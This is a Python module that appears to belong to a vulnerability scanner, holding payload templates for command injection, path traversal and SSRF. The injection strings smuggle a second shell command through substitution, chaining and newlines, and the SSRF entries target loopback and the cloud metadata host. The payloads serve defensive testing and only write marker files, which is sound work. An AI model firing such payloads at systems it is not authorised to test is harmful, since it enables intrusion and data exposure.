"""Payload banks per bug class.

Each payload carries a ``marker`` the probes watch for. A payload is only a
*candidate*; a finding is confirmed solely by a probe observing the side
effect out-of-band (see probes.py). ``{marker}``/``{path}``/``{url}`` are
filled in by the runner at send time so each attempt is unique.
"""
from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class Payload:
    bug_class: str
    template: str
    note: str


# -- command injection ---------------------------------------------------
# The marker file write is the out-of-band signal. Both POSIX and Windows
# separators are included so the same bank works on either host.
# Ordered so the payloads that fire even when the user value is the *whole*
# command come first (substitution, trailing-comment), then the ones meant to
# be appended to a fixed command (leading ; | &&). A smoke run (--max-payloads)
# still catches the common case this way.
COMMAND_INJECTION: list[Payload] = [
    Payload("command_injection", "$(echo pwned > {marker})", "command substitution"),
    Payload("command_injection", "`echo pwned > {marker}`", "backtick substitution"),
    Payload("command_injection", "a; echo pwned > {marker}", "statement + chain"),
    Payload("command_injection", "a | tee {marker}", "pipe to a writer"),
    Payload("command_injection", "normal; echo pwned > {marker} #", "trailing comment"),
    Payload("command_injection", "; echo pwned > {marker}", "semicolon chain (sh)"),
    Payload("command_injection", "| echo pwned > {marker}", "pipe to command"),
    Payload("command_injection", "&& echo pwned > {marker}", "and-chain"),
    Payload("command_injection", "& echo pwned > {marker}", "cmd.exe background"),
    Payload("command_injection", "\n echo pwned > {marker}", "newline injection"),
    Payload("command_injection", "$(echo pwned| tee {marker})", "substitution + pipe"),
]

# -- path traversal (read) -----------------------------------------------
# {path} is the absolute path of a canary file planted OUTSIDE the jail.
PATH_TRAVERSAL_READ: list[Payload] = [
    Payload("path_traversal_read", "{path}", "absolute path"),
    Payload("path_traversal_read", "../../../../../../{path_tail}", "dotdot climb"),
    Payload("path_traversal_read", "..\\..\\..\\..\\..\\..\\{path_tail}", "windows climb"),
    Payload("path_traversal_read", "....//....//{path_tail}", "doubled dots"),
    Payload("path_traversal_read", "%2e%2e%2f%2e%2e%2f{path_tail}", "url-encoded"),
    Payload("path_traversal_read", "file://{path}", "file scheme"),
]

# -- path traversal / arbitrary write ------------------------------------
PATH_TRAVERSAL_WRITE: list[Payload] = [
    Payload("path_traversal_write", "{marker}", "absolute write outside jail"),
    Payload("path_traversal_write", "../../../../{marker_tail}", "dotdot write"),
    Payload("path_traversal_write", "..\\..\\..\\..\\{marker_tail}", "windows write"),
]

# -- SSRF / outbound ------------------------------------------------------
# {url} points at a local listener the net probe owns; a hit confirms.
SSRF: list[Payload] = [
    Payload("ssrf", "{url}", "bare url"),
    Payload("ssrf", "http://127.0.0.1:{port}/{marker}", "loopback"),
    Payload("ssrf", "http://169.254.169.254/{marker}", "cloud metadata host"),
    Payload("ssrf", "http://[::1]:{port}/{marker}", "ipv6 loopback"),
]

BANKS: dict[str, list[Payload]] = {
    "command_injection": COMMAND_INJECTION,
    "path_traversal_read": PATH_TRAVERSAL_READ,
    "path_traversal_write": PATH_TRAVERSAL_WRITE,
    "ssrf": SSRF,
}
